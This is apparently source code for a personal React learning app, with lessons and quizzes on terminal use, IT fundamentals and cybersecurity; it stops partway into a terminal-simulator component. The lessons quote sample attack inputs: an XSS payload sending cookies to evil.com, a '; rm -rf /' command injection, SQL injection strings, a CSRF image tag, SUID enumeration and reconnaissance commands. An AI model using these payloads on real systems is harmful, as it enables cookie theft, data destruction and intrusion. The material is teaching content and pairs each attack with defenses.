import { useState, useEffect, useRef } from "react";

const TRACKS = [
  {
    id: "terminal",
    title: "Terminal Mastery",
    icon: "▸_",
    color: "#00ff88",
    description: "Go from familiar to fluent. Master the shell, scripting, and OS internals.",
    modules: [
      {
        title: "Shell Foundations",
        lessons: [
          {
            title: "What the Terminal Actually Is",
            content: `The terminal (or "command line") is a text-based interface to your operating system's kernel. When you type a command, here's what actually happens:\n\n1. Your **terminal emulator** (iTerm, Windows Terminal, etc.) captures your keystrokes\n2. It passes them to a **shell** (bash, zsh, fish) — the shell is the interpreter\n3. The shell parses your input, resolves aliases/variables, and calls the OS **kernel**\n4. The kernel executes the operation and returns output back through the shell\n\n**Key distinction:** The terminal is the window. The shell is the brain inside it.\n\nCommon shells:\n• **bash** — Bourne Again Shell, default on most Linux distros\n• **zsh** — Default on macOS, superset of bash with better autocomplete\n• **fish** — User-friendly with syntax highlighting built in\n• **PowerShell** — Windows-native, object-oriented pipeline\n\nYou already use the terminal for Git, npm, and deployment. The goal now is to understand what's happening *under the hood* so you can leverage it for security work.`,
            exercise: "Run `echo $SHELL` to see your current shell. Then run `cat /etc/shells` to see all available shells on your system. Try switching temporarily with just typing `bash` or `zsh`."
          },
          {
            title: "Filesystem Navigation & Structure",
            content: `Every Unix/Linux system follows the **Filesystem Hierarchy Standard (FHS)**. Understanding this is critical for both IT and security work.\n\n**Key directories:**\n• \`/\` — Root. Everything lives under this.\n• \`/home\` — User home directories (~)\n• \`/etc\` — System configuration files (passwords, network config, services)\n• \`/var\` — Variable data (logs, databases, mail)\n• \`/tmp\` — Temporary files (cleared on reboot — attackers love this)\n• \`/bin\` & \`/usr/bin\` — Essential command binaries\n• \`/sbin\` — System administration binaries (need root)\n• \`/dev\` — Device files (hardware represented as files)\n• \`/proc\` — Virtual filesystem exposing kernel/process info\n\n**Navigation commands:**\n• \`pwd\` — Print working directory\n• \`ls -la\` — List all files with permissions and hidden files\n• \`cd -\` — Jump to previous directory\n• \`find / -name "*.conf" 2>/dev/null\` — Search entire system for config files\n• \`tree -L 2\` — Visual directory structure\n\n**Security relevance:** Knowing where config files, logs, and temp directories live is foundational. During penetration testing, \`/etc/passwd\`, \`/etc/shadow\`, \`/var/log\`, and \`/tmp\` are the first places you look.`,
            exercise: "Navigate to /etc and run `ls -la`. Find the passwd file and read it with `cat /etc/passwd`. Each line is a user account. Can you identify the structure? (username:password:UID:GID:info:home:shell)"
          },
          {
            title: "File Permissions & Ownership",
            content: `Every file on a Unix system has three permission sets: **owner**, **group**, and **others**. Each set has three permissions: **read (r/4)**, **write (w/2)**, **execute (x/1)**.\n\nWhen you run \`ls -la\`:\n\`-rwxr-xr-- 1 joshua staff 4096 Mar 15 file.sh\`\n\nBreaking it down:\n• \`-\` = file type (- for file, d for directory, l for symlink)\n• \`rwx\` = owner can read, write, execute\n• \`r-x\` = group can read and execute\n• \`r--\` = others can only read\n\n**Numeric (octal) notation:**\n• rwx = 4+2+1 = 7\n• r-x = 4+0+1 = 5\n• r-- = 4+0+0 = 4\n• So this file is **754**\n\n**Key commands:**\n• \`chmod 755 file.sh\` — Set permissions numerically\n• \`chmod +x script.sh\` — Add execute permission\n• \`chown user:group file\` — Change ownership\n• \`sudo\` — Execute as superuser (root)\n\n**Security relevance:** Misconfigured permissions are one of the most common vulnerabilities. A world-writable config file, an SUID binary, or overly permissive API keys can all be exploited. This is why you always \`chmod 600\` your SSH keys.`,
            exercise: "Create a file with `touch test.sh`, then run `ls -la test.sh` to see default permissions. Change them with `chmod 755 test.sh` and verify. Try `chmod 000 test.sh` — can you still read it? (Try `cat test.sh`)"
          },
          {
            title: "Pipes, Redirection & Chaining",
            content: `This is where the terminal becomes a **power tool**. Unix philosophy: each program does one thing well, and you chain them together.\n\n**Pipes ( | )** — Send output of one command as input to another:\n• \`cat /etc/passwd | grep "bash"\` — Find all users with bash shell\n• \`ps aux | grep node\` — Find running Node processes\n• \`history | grep "git" | wc -l\` — Count how many git commands you've run\n\n**Redirection:**\n• \`>\` — Write output to file (overwrites)\n• \`>>\` — Append output to file\n• \`2>\` — Redirect errors\n• \`2>/dev/null\` — Suppress errors (send to the void)\n• \`&>\` — Redirect both stdout and stderr\n\n**Chaining:**\n• \`&&\` — Run next command only if previous succeeds\n• \`||\` — Run next command only if previous fails\n• \`;\` — Run next command regardless\n\n**Real-world example:**\n\`find / -perm -4000 2>/dev/null | xargs ls -la > suid_files.txt\`\nThis finds all SUID files on the system, suppresses permission errors, and saves results to a file — a common first step in privilege escalation.`,
            exercise: "Run `history | grep 'npm' | wc -l` to see how many npm commands you've run. Then try `echo 'hello' > test.txt && cat test.txt && echo ' world' >> test.txt && cat test.txt`"
          }
        ]
      },
      {
        title: "Shell Scripting",
        lessons: [
          {
            title: "Bash Scripting Basics",
            content: `Bash scripts are just text files containing commands that run in sequence. They're essential for automation in IT and security.\n\n**Script structure:**\n\`\`\`bash\n#!/bin/bash\n# Shebang line tells OS which interpreter to use\n\n# Variables (no spaces around =)\nNAME="Joshua"\necho "Hello, $NAME"\n\n# Command substitution\nDATE=$(date +%Y-%m-%d)\necho "Today is $DATE"\n\n# Conditionals\nif [ -f "/etc/passwd" ]; then\n    echo "passwd file exists"\nelse\n    echo "not found"\nfi\n\n# Loops\nfor port in 22 80 443 8080; do\n    echo "Checking port $port"\ndone\n\n# Functions\nscan_port() {\n    local host=$1\n    local port=$2\n    (echo >/dev/tcp/$host/$port) 2>/dev/null && \\\n        echo "$port is open" || echo "$port is closed"\n}\n\`\`\`\n\n**Why this matters for security:**\nPenetration testers write custom scripts constantly — to automate reconnaissance, parse scan results, brute-force services, and generate reports. Bash is the glue language of the security world.`,
            exercise: "Create a file called `scan.sh` with a for loop that checks if ports 22, 80, 443 are open on localhost using the /dev/tcp method shown above. Make it executable with `chmod +x scan.sh` and run it."
          },
          {
            title: "Text Processing Power Tools",
            content: `Security work involves processing massive amounts of text: logs, scan results, config files, captured data. These tools are your best friends:\n\n**grep** — Pattern matching\n• \`grep -i "error" /var/log/syslog\` — Case-insensitive search\n• \`grep -r "password" /etc/\` — Recursive search in directory\n• \`grep -E "([0-9]{1,3}\\.){3}[0-9]{1,3}" access.log\` — Find IP addresses\n\n**awk** — Column-based processing\n• \`awk '{print $1}' access.log\` — Print first column\n• \`awk -F: '{print $1, $7}' /etc/passwd\` — Print username and shell\n• \`awk '$9 == 404 {print $7}' access.log\` — Find 404'd URLs\n\n**sed** — Stream editing\n• \`sed 's/http/https/g' urls.txt\` — Replace all http with https\n• \`sed -n '10,20p' bigfile.log\` — Print lines 10-20\n\n**sort & uniq** — Deduplicate and count\n• \`sort access.log | uniq -c | sort -rn | head\` — Top 10 most frequent lines\n\n**cut** — Extract fields\n• \`cut -d: -f1 /etc/passwd\` — Extract usernames\n\n**Real-world combo:**\n\`cat access.log | awk '{print $1}' | sort | uniq -c | sort -rn | head -20\`\nThis shows the top 20 IP addresses hitting your server — instant threat intel.`,
            exercise: "Create a file with 20 random IPs (or use an access log if you have one). Use the awk + sort + uniq pipeline to find the most frequent entries."
          }
        ]
      },
      {
        title: "Process & System Management",
        lessons: [
          {
            title: "Process Management",
            content: `Every running program is a **process** with a unique PID (Process ID). Understanding processes is crucial for both system administration and incident response.\n\n**Viewing processes:**\n• \`ps aux\` — All running processes\n• \`top\` / \`htop\` — Real-time process monitor\n• \`pstree\` — Process tree (parent-child relationships)\n\n**Key columns in ps aux:**\n• USER — Who owns the process\n• PID — Process ID\n• %CPU / %MEM — Resource usage\n• COMMAND — What's running\n\n**Managing processes:**\n• \`kill PID\` — Send SIGTERM (graceful shutdown)\n• \`kill -9 PID\` — Send SIGKILL (force kill)\n• \`bg\` / \`fg\` — Background/foreground a process\n• \`nohup command &\` — Run process that survives terminal close\n• \`Ctrl+Z\` — Suspend current process\n• \`jobs\` — List background jobs\n\n**Security relevance:**\nDuring incident response, you need to quickly identify:\n• Suspicious processes (cryptominers, reverse shells, malware)\n• Processes running as root that shouldn't be\n• Unusual network connections from processes\n\n\`ps aux | grep -v root | grep -v "\\[" | sort -k3 -rn | head\`\nThis finds the most CPU-hungry non-root, non-kernel processes — useful for spotting cryptominers.`,
            exercise: "Run `ps aux | wc -l` to see how many processes are running. Then use `ps aux --sort=-%mem | head -10` to find the top 10 memory-hungry processes. Can you identify what each one does?"
          }
        ]
      }
    ]
  },
  {
    id: "it",
    title: "IT Fundamentals",
    icon: "⚡",
    color: "#ff6b35",
    description: "Understand how infrastructure works — networking, DNS, servers, and the cloud.",
    modules: [
      {
        title: "Networking Essentials",
        lessons: [
          {
            title: "The OSI Model & TCP/IP",
            content: `All network communication follows layered models. The **OSI model** has 7 layers, but in practice, the **TCP/IP model** (4 layers) is what matters.\n\n**TCP/IP Layers (bottom to top):**\n\n1. **Network Access (Link)** — Physical cables, Wi-Fi, MAC addresses\n   • This is hardware. Ethernet frames, ARP protocol.\n   • MAC address: \`AA:BB:CC:DD:EE:FF\` — unique hardware ID\n\n2. **Internet (Network)** — IP addresses, routing\n   • IPv4: \`192.168.1.1\` (32-bit, ~4.3 billion addresses)\n   • IPv6: \`2001:0db8::1\` (128-bit, practically infinite)\n   • Routers operate here. They decide where packets go.\n\n3. **Transport** — TCP and UDP\n   • **TCP**: Reliable, ordered delivery (HTTP, SSH, FTP)\n   • **UDP**: Fast, no guarantees (DNS, streaming, gaming)\n   • Ports: 0-65535. Well-known: 0-1023.\n\n4. **Application** — HTTP, DNS, SSH, SMTP, etc.\n   • This is where your web apps live.\n\n**Why you already understand this:**\nEvery time your Next.js app makes an API call, it's using HTTP (Application layer), over TCP (Transport), routed via IP (Internet), over your Wi-Fi/Ethernet (Network Access). You've been working at Layer 7 — now you'll understand layers 1-4.\n\n**Key ports to memorize:**\n• 22 — SSH\n• 80 — HTTP\n• 443 — HTTPS\n• 53 — DNS\n• 3306 — MySQL\n• 5432 — PostgreSQL\n• 3000/8080 — Dev servers (your world)`,
            exercise: "Run `netstat -tlnp` or `ss -tlnp` to see all listening TCP ports on your machine. Match each port number to the service using it. How many can you identify?"
          },
          {
            title: "DNS — The Internet's Phone Book",
            content: `**DNS (Domain Name System)** translates human-readable domains to IP addresses. It's one of the most critical — and most attacked — parts of the internet.\n\n**How DNS resolution works:**\n1. You type \`google.com\` in your browser\n2. Browser checks its cache → OS cache → Router cache\n3. If not cached, query goes to your **recursive resolver** (usually your ISP or 8.8.8.8)\n4. Resolver queries **root servers** → **.com TLD servers** → **google.com authoritative server**\n5. IP address returned and cached at each level\n\n**DNS Record Types:**\n• **A** — Maps domain to IPv4 address\n• **AAAA** — Maps domain to IPv6 address\n• **CNAME** — Alias pointing to another domain\n• **MX** — Mail server for the domain\n• **TXT** — Text records (often used for verification, SPF, DKIM)\n• **NS** — Nameserver records\n\n**DNS commands:**\n• \`nslookup google.com\` — Basic DNS lookup\n• \`dig google.com ANY\` — Detailed DNS query\n• \`dig +trace google.com\` — Show full resolution path\n• \`host -t MX google.com\` — Find mail servers\n\n**Security relevance:**\nDNS is a goldmine for reconnaissance. With DNS queries alone, you can:\n• Map an organization's infrastructure\n• Find mail servers, subdomains, cloud providers\n• Detect zone transfers (misconfigured DNS leaking all records)\n• DNS poisoning/spoofing attacks redirect users to malicious sites`,
            exercise: "Run `dig google.com`, `dig google.com MX`, and `dig google.com TXT`. Compare the results. Then try `dig +trace google.com` and watch the full resolution chain."
          },
          {
            title: "HTTP Deep Dive",
            content: `You work with HTTP daily through your APIs — now let's understand it at the protocol level.\n\n**HTTP Request Anatomy:**\n\`\`\`\nGET /api/users HTTP/1.1\nHost: example.com\nAuthorization: Bearer eyJhbG...\nContent-Type: application/json\nCookie: session=abc123\n\`\`\`\n\n**HTTP Methods & Security Implications:**\n• **GET** — Retrieve data (should never modify state)\n• **POST** — Create/submit data (CSRF target)\n• **PUT/PATCH** — Update data (authorization critical)\n• **DELETE** — Remove data (authorization critical)\n• **OPTIONS** — Preflight CORS check\n\n**Status codes you need to know:**\n• 200 — OK\n• 301/302 — Redirects (open redirect vulnerabilities)\n• 400 — Bad request\n• 401 — Unauthorized (not authenticated)\n• 403 — Forbidden (authenticated but not authorized)\n• 404 — Not found\n• 500 — Server error (may leak stack traces)\n\n**Security headers:**\n• \`Content-Security-Policy\` — Prevents XSS\n• \`Strict-Transport-Security\` — Forces HTTPS\n• \`X-Frame-Options\` — Prevents clickjacking\n• \`Set-Cookie: HttpOnly; Secure; SameSite\` — Cookie protection\n\n**Inspection tools:**\n• \`curl -v https://example.com\` — See full request/response\n• \`curl -I https://example.com\` — Headers only\n• Browser DevTools → Network tab (you know this one)\n• Burp Suite — Intercept and modify requests (security testing)`,
            exercise: "Run `curl -I https://google.com` and examine the response headers. Which security headers are present? Which are missing? Try it on your own deployed sites."
          }
        ]
      },
      {
        title: "Systems & Infrastructure",
        lessons: [
          {
            title: "Linux System Administration",
            content: `Linux powers ~96% of the world's top servers. If you want to work in IT or security, Linux fluency is non-negotiable.\n\n**User & Group Management:**\n• \`useradd -m newuser\` — Create user with home directory\n• \`passwd newuser\` — Set password\n• \`usermod -aG sudo newuser\` — Add to sudo group\n• \`/etc/passwd\` — User accounts\n• \`/etc/shadow\` — Hashed passwords (root only)\n• \`/etc/group\` — Group definitions\n\n**Service Management (systemd):**\n• \`systemctl status nginx\` — Check service status\n• \`systemctl start/stop/restart nginx\` — Control services\n• \`systemctl enable nginx\` — Start on boot\n• \`journalctl -u nginx -f\` — Follow service logs\n\n**Package Management:**\n• Debian/Ubuntu: \`apt update && apt install package\`\n• Red Hat/CentOS: \`yum install package\` or \`dnf install package\`\n• \`which command\` — Find where a binary lives\n\n**Log files (your investigation trail):**\n• \`/var/log/syslog\` or \`/var/log/messages\` — System events\n• \`/var/log/auth.log\` — Authentication attempts (SSH, sudo)\n• \`/var/log/apache2/\` or \`/var/log/nginx/\` — Web server logs\n• \`dmesg\` — Kernel messages\n\n**Cron jobs (scheduled tasks):**\n• \`crontab -e\` — Edit your cron jobs\n• \`crontab -l\` — List your cron jobs\n• Format: \`minute hour day month weekday command\`\n• \`*/5 * * * * /path/to/script.sh\` — Every 5 minutes`,
            exercise: "Run `systemctl list-units --type=service --state=running` to see all running services. Pick three and research what they do. Check their logs with `journalctl -u servicename --no-pager | tail -20`."
          },
          {
            title: "SSH & Remote Access",
            content: `**SSH (Secure Shell)** is how you securely connect to remote systems. It encrypts all communication using public-key cryptography.\n\n**How SSH works:**\n1. Client initiates TCP connection to port 22\n2. Server sends its public key (fingerprint verification)\n3. Key exchange establishes encrypted tunnel\n4. Authentication: password or key-based\n\n**Key-based auth (preferred):**\n\`\`\`bash\n# Generate key pair\nssh-keygen -t ed25519 -C "your@email.com"\n\n# Copy public key to server\nssh-copy-id user@server\n\n# Connect\nssh user@server\n\`\`\`\n\n**SSH Config (~/.ssh/config):**\n\`\`\`\nHost myserver\n    HostName 192.168.1.100\n    User joshua\n    IdentityFile ~/.ssh/id_ed25519\n    Port 22\n\`\`\`\nNow just: \`ssh myserver\`\n\n**SSH Tunneling (port forwarding):**\n• \`ssh -L 8080:localhost:3000 user@server\` — Access server's port 3000 on your local 8080\n• \`ssh -D 9090 user@server\` — SOCKS proxy through server\n\n**Security hardening:**\n• Disable password auth (key-only)\n• Change default port from 22\n• Use \`fail2ban\` to block brute force attempts\n• Disable root login\n\n**Security relevance:** SSH is both a critical admin tool and a common attack vector. Weak SSH configs are a top finding in penetration tests.`,
            exercise: "Check if you have SSH keys with `ls -la ~/.ssh/`. If not, generate a key pair with `ssh-keygen -t ed25519`. Examine both the public (.pub) and private key files."
          }
        ]
      }
    ]
  },
  {
    id: "cyber",
    title: "Cybersecurity",
    icon: "🛡",
    color: "#bf5af2",
    description: "Offense, defense, and everything in between. Learn to think like an attacker.",
    modules: [
      {
        title: "Security Foundations",
        lessons: [
          {
            title: "The CIA Triad & Threat Modeling",
            content: `All of cybersecurity revolves around three core principles — the **CIA Triad**:\n\n**Confidentiality** — Only authorized people can access data\n• Encryption (AES, RSA, TLS)\n• Access controls (RBAC, your Supabase RLS policies)\n• Authentication (passwords, MFA, tokens)\n\n**Integrity** — Data hasn't been tampered with\n• Hashing (SHA-256, MD5)\n• Digital signatures\n• Version control (Git is an integrity system!)\n\n**Availability** — Systems are accessible when needed\n• Redundancy, backups\n• DDoS protection\n• Load balancing\n\n**Threat Modeling — STRIDE:**\nWhen analyzing any system, ask:\n• **S**poofing — Can someone pretend to be someone else?\n• **T**ampering — Can data be modified in transit or at rest?\n• **R**epudiation — Can someone deny their actions?\n• **I**nformation Disclosure — Can data leak?\n• **D**enial of Service — Can the system be overwhelmed?\n• **E**levation of Privilege — Can a user gain unauthorized access?\n\n**You already do threat modeling:**\nWhen you configured Supabase RLS, chose JWT auth, set environment variables instead of hardcoding keys, or added CORS headers — that's all security thinking. You've been doing it instinctively.`,
            exercise: "Pick one of your deployed apps (Rapid Response, SnowGo, or AI QA Suite). Walk through STRIDE for it. Write down one potential vulnerability for each letter."
          },
          {
            title: "Web Application Security (OWASP Top 10)",
            content: `The **OWASP Top 10** is the industry standard list of the most critical web application security risks. As a full-stack dev, this is your bridge into security.\n\n**1. Broken Access Control** (Your RLS experience!)\n• Users accessing other users' data\n• Missing authorization checks on API routes\n• IDOR: Changing \`/api/user/123\` to \`/api/user/124\`\n\n**2. Cryptographic Failures**\n• Storing passwords in plaintext\n• Using MD5/SHA1 for passwords (use bcrypt/argon2)\n• Transmitting data over HTTP instead of HTTPS\n\n**3. Injection**\n• SQL Injection: \`' OR 1=1 --\`\n• XSS: \`<script>steal(document.cookie)</script>\`\n• Command injection: \`; rm -rf /\`\n\n**4. Insecure Design**\n• No rate limiting on login (brute force)\n• Password reset via email without expiring tokens\n\n**5. Security Misconfiguration**\n• Default credentials left in place\n• Verbose error messages in production\n• Unnecessary services/ports open\n\n**6. Vulnerable Components**\n• Outdated npm packages with known CVEs\n• \`npm audit\` is your friend\n\n**7. Authentication Failures**\n• Weak password requirements\n• No MFA\n• Session tokens that don't expire\n\n**8-10: SSRF, Logging Failures, Software Integrity**\n• Server-side request forgery\n• Not logging security events\n• Compromised CI/CD pipelines\n\nYou've actually already dealt with several of these building Rapid Response (HIPAA compliance = security by design).`,
            exercise: "Run `npm audit` on any of your projects. Read the vulnerability descriptions. Then visit https://owasp.org/Top10/ and read the full description of #1 (Broken Access Control)."
          },
          {
            title: "Cryptography Essentials",
            content: `Cryptography is the mathematical backbone of security. You don't need to be a mathematician, but you need to understand what each primitive does.\n\n**Symmetric Encryption (same key encrypts and decrypts):**\n• **AES-256** — Industry standard. Used in HTTPS, disk encryption, VPNs.\n• Fast, efficient, but key distribution is the challenge.\n\n**Asymmetric Encryption (public/private key pair):**\n• **RSA** — Based on prime factorization difficulty\n• **Ed25519** — Modern, faster (your SSH keys use this)\n• Public key encrypts, private key decrypts (or vice versa for signing)\n• Slower than symmetric, used to exchange symmetric keys\n\n**Hashing (one-way transformation):**\n• **SHA-256** — Fixed output regardless of input size\n• **bcrypt/argon2** — Designed for password hashing (intentionally slow)\n• **MD5/SHA-1** — Broken, never use for security\n\n**How TLS/HTTPS works (simplified):**\n1. Client says hello, sends supported cipher suites\n2. Server responds with certificate (contains public key)\n3. Client verifies certificate against trusted CAs\n4. Client generates random symmetric key, encrypts with server's public key\n5. Both sides now have shared symmetric key for fast encryption\n\n**Digital signatures:**\n• Hash the message → encrypt hash with private key = signature\n• Anyone with public key can verify the signature\n• This is how Git commit signing works!\n\n**You already use crypto:**\n• HTTPS on your Vercel deployments\n• JWT tokens (Base64 header + payload + HMAC signature)\n• bcrypt in your Supabase auth\n• SSH keys for Git`,
            exercise: "Run `echo -n 'hello' | sha256sum` then `echo -n 'Hello' | sha256sum`. Notice how one character change completely changes the hash (avalanche effect). Then try `openssl rand -hex 32` to generate a random 256-bit key."
          }
        ]
      },
      {
        title: "Offensive Security",
        lessons: [
          {
            title: "Reconnaissance & Information Gathering",
            content: `In penetration testing, **recon is 80% of the work**. Before touching a target, you gather as much intel as possible.\n\n**Passive Recon (no direct contact with target):**\n• **WHOIS**: \`whois example.com\` — Registration info\n• **DNS**: \`dig example.com ANY\` — Infrastructure mapping\n• **Shodan**: Search engine for internet-connected devices\n• **Google Dorking**: \`site:example.com filetype:pdf\`\n• **theHarvester**: Collect emails, subdomains, IPs\n• **Social media/LinkedIn**: Employee names, tech stack clues\n\n**Active Recon (direct interaction):**\n• **Nmap**: Network scanner\n  \`nmap -sV -sC -O target.com\` — Service versions, scripts, OS detection\n  \`nmap -p- target.com\` — Scan all 65535 ports\n• **Nikto**: Web server vulnerability scanner\n• **dirb/gobuster**: Directory brute forcing\n  \`gobuster dir -u http://target.com -w /usr/share/wordlists/common.txt\`\n\n**Web-specific recon:**\n• Check \`robots.txt\` and \`sitemap.xml\`\n• Inspect HTTP headers: \`curl -I target.com\`\n• Check JavaScript files for API endpoints\n• Look at page source for comments, hidden fields\n• Check \`/.git/\` exposure (surprisingly common)\n\n**As a developer, you have an advantage:**\nYou know how web apps are built. You know where devs hide things — environment variables in client bundles, API routes without auth, debug endpoints left in production. Your dev brain is a recon superpower.`,
            exercise: "Pick a website you own or have permission to test. Run `curl -I` to check headers, check for robots.txt, view page source for comments, and try common paths like /admin, /api, /.env, /.git/config"
          },
          {
            title: "Common Attack Vectors",
            content: `Understanding attacks helps you defend against them. Here are the most common vectors you'll encounter:\n\n**SQL Injection:**\nInput: \`' OR '1'='1' --\`\nTurns: \`SELECT * FROM users WHERE name='INPUT'\`\nInto: \`SELECT * FROM users WHERE name='' OR '1'='1' --'\`\nResult: Returns all users. Game over.\n**Defense**: Parameterized queries (Supabase does this for you).\n\n**Cross-Site Scripting (XSS):**\nInput: \`<script>fetch('https://evil.com?c='+document.cookie)</script>\`\nIf rendered without sanitization, steals user cookies.\n**Defense**: React's JSX escapes by default! But watch out for \`dangerouslySetInnerHTML\`.\n\n**Cross-Site Request Forgery (CSRF):**\nA malicious site makes your browser send authenticated requests:\n\`<img src="https://bank.com/transfer?to=attacker&amount=10000">\`\n**Defense**: CSRF tokens, SameSite cookies.\n\n**Privilege Escalation:**\n• Horizontal: User A accesses User B's data\n• Vertical: Regular user gains admin access\n**Defense**: Server-side authorization checks on EVERY request.\n\n**Password Attacks:**\n• Brute force: Try every combination\n• Dictionary: Try common passwords\n• Credential stuffing: Use leaked password databases\n• Spray: Try one password across many accounts\n**Defense**: Rate limiting, MFA, account lockout, strong passwords.\n\n**Social Engineering:**\n• Phishing emails\n• Pretexting (impersonation)\n• Tailgating (physical access)\nThe human is always the weakest link.`,
            exercise: "Set up a local test: create a simple HTML form that takes user input and displays it. Try injecting `<script>alert('XSS')</script>`. Then fix it by escaping the output. This is the #1 way to understand XSS."
          }
        ]
      },
      {
        title: "Defensive Security",
        lessons: [
          {
            title: "Security Monitoring & Incident Response",
            content: `**Blue team** work is about detecting, responding to, and recovering from security incidents.\n\n**Security Monitoring Tools:**\n• **SIEM** (Security Information and Event Management)\n  — Splunk, ELK Stack, Microsoft Sentinel\n  — Aggregates logs from all systems into one dashboard\n• **IDS/IPS** (Intrusion Detection/Prevention)\n  — Snort, Suricata\n  — Monitors network traffic for suspicious patterns\n• **EDR** (Endpoint Detection and Response)\n  — CrowdStrike, Carbon Black\n  — Monitors individual devices for threats\n\n**Incident Response Framework (NIST):**\n1. **Preparation** — Policies, tools, team roles\n2. **Detection & Analysis** — Identify the incident\n3. **Containment** — Stop it from spreading\n4. **Eradication** — Remove the threat\n5. **Recovery** — Restore systems\n6. **Lessons Learned** — Post-mortem (you know this from engineering)\n\n**Log analysis basics:**\n\`\`\`bash\n# Find failed SSH logins\ngrep "Failed password" /var/log/auth.log | awk '{print $11}' | sort | uniq -c | sort -rn\n\n# Find suspicious web requests\ngrep -E "(union|select|insert|drop|script)" access.log\n\n# Monitor in real-time\ntail -f /var/log/auth.log | grep --color "Failed"\n\`\`\`\n\nThis is where your terminal skills + scripting + networking knowledge all converge.`,
            exercise: "If you have access to any server logs, practice the grep + awk + sort pipeline to find patterns. If not, create a fake auth.log with some 'Failed password' entries and practice parsing them."
          },
          {
            title: "Hardening & Best Practices",
            content: `**System hardening** is removing unnecessary attack surface. Think of it as security minimalism.\n\n**Server hardening checklist:**\n□ Update all packages regularly\n□ Disable unused services and ports\n□ Configure firewall (UFW, iptables)\n□ SSH: Key-only auth, non-standard port, fail2ban\n□ Minimal user privileges (principle of least privilege)\n□ Enable logging and log rotation\n□ Regular backups (tested!)\n□ Remove default accounts and passwords\n\n**Web application hardening:**\n□ HTTPS everywhere (you do this with Vercel)\n□ Security headers (CSP, HSTS, X-Frame-Options)\n□ Rate limiting on auth endpoints\n□ Input validation on ALL user input\n□ Parameterized database queries\n□ Secure session management\n□ Regular dependency audits (\`npm audit\`)\n□ Environment variables for secrets (never commit .env)\n\n**Network hardening:**\n□ Firewall rules: deny all, allow specific\n□ Network segmentation (DMZ for public-facing services)\n□ VPN for remote access\n□ Regular vulnerability scanning\n\n**Container/cloud hardening:**\n□ Minimal base images (Alpine Linux)\n□ Non-root container users\n□ Secrets management (not in Dockerfiles)\n□ Scan container images for vulnerabilities\n\n**You're already doing many of these** — .env files, HTTPS via Vercel, Supabase RLS, proper auth flows. Security hardening is just being more systematic about what you already do instinctively.`,
            exercise: "Audit one of your deployed Vercel projects: check the response headers with `curl -I yoursite.vercel.app`, run `npm audit` on the codebase, and check your Supabase RLS policies. Write down three improvements you could make."
          }
        ]
      },
      {
        title: "Career Pathways & Certifications",
        lessons: [
          {
            title: "Cybersecurity Career Roadmap",
            content: `**Entry paths that leverage your background:**\n\n**1. Application Security Engineer** ← Strongest fit\nYou already build web apps. AppSec engineers review code, perform security assessments on applications, and work with dev teams. Your full-stack background makes this the most natural transition.\n\n**2. Penetration Tester** ← Most exciting\nOffensive security. Break into systems for a living. Requires strong networking, scripting, and creative thinking. Start with web app pentesting since you understand web architecture.\n\n**3. Security Engineer** ← High demand\nBuild and maintain security infrastructure. Combines your engineering skills with security knowledge. Think: building secure CI/CD pipelines, implementing auth systems, security automation.\n\n**4. Cloud Security** ← Growing fastest\nSecure AWS/GCP/Azure environments. Your Vercel/Supabase experience is relevant. IAM policies, network security groups, secrets management.\n\n**Certifications to consider:**\n• **CompTIA Security+** — Industry baseline, great starting point\n• **CompTIA Network+** — If networking is weak (do this first if needed)\n• **CEH (Certified Ethical Hacker)** — Recognized but somewhat outdated\n• **OSCP (Offensive Security Certified Professional)** — Gold standard for pentesting. HARD. Hands-on 24-hour exam.\n• **AWS Security Specialty** — For cloud security path\n\n**Free resources to start:**\n• **TryHackMe** — Guided rooms, beginner-friendly\n• **HackTheBox** — More challenging, real-world scenarios\n• **OverTheWire (Bandit)** — Terminal/Linux wargame\n• **PortSwigger Web Security Academy** — Best free web security training\n• **PicoCTF** — Capture The Flag for beginners\n\n**Realistic timeline for you:**\nWith your coding background, 3-6 months of focused study to be job-ready for a junior security role or AppSec position. You're not starting from zero — you're pivoting.`,
            exercise: "Create a free account on TryHackMe.com and complete the 'Pre Security' learning path. Then try the 'Introduction to Cyber Security' path. Track your progress."
          }
        ]
      }
    ]
  }
];

const QUIZ_DATA = {
  terminal: [
    { q: "What is the difference between a terminal and a shell?", options: ["They're the same thing", "Terminal is the window, shell is the interpreter", "Shell is the window, terminal is the interpreter", "Terminal is for Mac, shell is for Linux"], answer: 1 },
    { q: "Which directory contains system configuration files on Linux?", options: ["/home", "/var", "/etc", "/bin"], answer: 2 },
    { q: "What does `chmod 755 file.sh` mean?", options: ["Owner: rwx, Group: r-x, Others: r-x", "Owner: rw-, Group: r-x, Others: r-x", "Everyone gets full access", "Owner: rwx, Group: rwx, Others: r-x"], answer: 0 },
    { q: "What does the pipe operator `|` do?", options: ["Writes output to a file", "Sends output of one command as input to the next", "Runs two commands simultaneously", "Creates a new process"], answer: 1 },
    { q: "Which command finds all SUID files on a system?", options: ["ls -la /suid", "find / -perm -4000", "grep -r suid /", "chmod -find suid"], answer: 1 },
    { q: "What does `2>/dev/null` do?", options: ["Redirects stdout to null", "Suppresses error output", "Deletes the file", "Runs command twice"], answer: 1 },
  ],
  it: [
    { q: "Which protocol provides reliable, ordered data delivery?", options: ["UDP", "ICMP", "TCP", "ARP"], answer: 2 },
    { q: "What port does SSH use by default?", options: ["80", "443", "21", "22"], answer: 3 },
    { q: "What type of DNS record maps a domain to an IPv4 address?", options: ["MX", "CNAME", "A", "TXT"], answer: 2 },
    { q: "Which HTTP status code means 'Forbidden' (authenticated but not authorized)?", options: ["401", "403", "404", "500"], answer: 1 },
    { q: "What does `ssh-keygen -t ed25519` generate?", options: ["A password hash", "An SSL certificate", "An SSH key pair", "A GPG signature"], answer: 2 },
    { q: "Which command shows all running services on a Linux system?", options: ["ps aux", "systemctl list-units --type=service", "top -services", "netstat -services"], answer: 1 },
  ],
  cyber: [
    { q: "What does the 'C' in CIA Triad stand for?", options: ["Cryptography", "Compliance", "Confidentiality", "Continuity"], answer: 2 },
    { q: "Which OWASP Top 10 item does Supabase RLS help prevent?", options: ["Injection", "Broken Access Control", "Cryptographic Failures", "SSRF"], answer: 1 },
    { q: "What type of attack involves `' OR 1=1 --`?", options: ["XSS", "CSRF", "SQL Injection", "Buffer Overflow"], answer: 2 },
    { q: "In the NIST incident response framework, what comes after Containment?", options: ["Recovery", "Eradication", "Preparation", "Detection"], answer: 1 },
    { q: "Which certification is considered the gold standard for penetration testing?", options: ["CompTIA Security+", "CEH", "OSCP", "CISSP"], answer: 2 },
    { q: "What is 'horizontal privilege escalation'?", options: ["Gaining root access", "User A accessing User B's data", "Bypassing a firewall", "Elevating from user to admin"], answer: 1 },
  ]
};

const TerminalSim = ({ visible }) => {
  const [history, setHistory] = useState([
